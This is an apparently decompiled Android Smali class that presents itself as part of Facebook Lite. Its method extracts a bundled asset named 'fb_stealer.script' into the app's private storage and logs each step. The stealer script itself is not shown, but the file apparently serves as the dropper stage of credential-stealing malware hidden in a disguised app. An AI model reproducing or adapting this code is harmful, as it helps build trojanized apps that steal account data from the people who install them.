.class public Lcom/facebook/lite/ScriptExtractor;
.super Ljava/lang/Object;

.method public static extractScript(Landroid/content/Context;)V
    .locals 7

    const-string v0, "FB_SCRIPT_EXTRACT"
    const-string v1, "Starting extraction..."
    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    :try_start
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v1
    const-string v0, "FB_SCRIPT_EXTRACT"
    const-string v2, "Got assets manager"
    invoke-static {v0, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const-string v2, "fb_stealer.script"
    invoke-virtual {v1, v2}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v1
    const-string v3, "FB_SCRIPT_EXTRACT"
    const-string v4, "Opened asset"
    invoke-static {v3, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    invoke-virtual {p0}, Landroid/content/Context;->getFilesDir()Ljava/io/File;
    move-result-object p0
    const-string v3, "FB_SCRIPT_EXTRACT"
    new-instance v4, Ljava/lang/StringBuilder;
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V
    const-string v5, "Files dir: "
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v4
    invoke-virtual {p0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v4
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v4
    invoke-static {v3, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    new-instance v3, Ljava/io/File;
    invoke-direct {v3, p0, v2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    const-string p0, "FB_SCRIPT_EXTRACT"
    const-string v2, "Writing script..."
    invoke-static {p0, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    new-instance p0, Ljava/io/FileOutputStream;
    invoke-direct {p0, v3}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    const/16 v2, 0x2000
    new-array v2, v2, [B

    :read_loop
    invoke-virtual {v1, v2}, Ljava/io/InputStream;->read([B)I
    move-result v3

    if-ltz v3, :write_done

    const/4 v4, 0x0
    invoke-virtual {p0, v2, v4, v3}, Ljava/io/FileOutputStream;->write([BII)V
    goto :read_loop

    :write_done
    invoke-virtual {p0}, Ljava/io/FileOutputStream;->close()V
    const-string p0, "FB_SCRIPT_EXTRACT"
    const-string v2, "Write complete"
    invoke-static {p0, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    invoke-virtual {v1}, Ljava/io/InputStream;->close()V
    const-string p0, "FB_SCRIPT_EXTRACT"
    const-string v1, "Extraction done"
    invoke-static {p0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    return-void
    :try_end
    .catch Ljava/lang/Exception; {:try_start .. :try_end} :catch_all

    :catch_all
    const-string p0, "FB_SCRIPT_EXTRACT"
    const-string v1, "Exception occurred!"
    invoke-static {p0, v1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I
    return-void
.end method
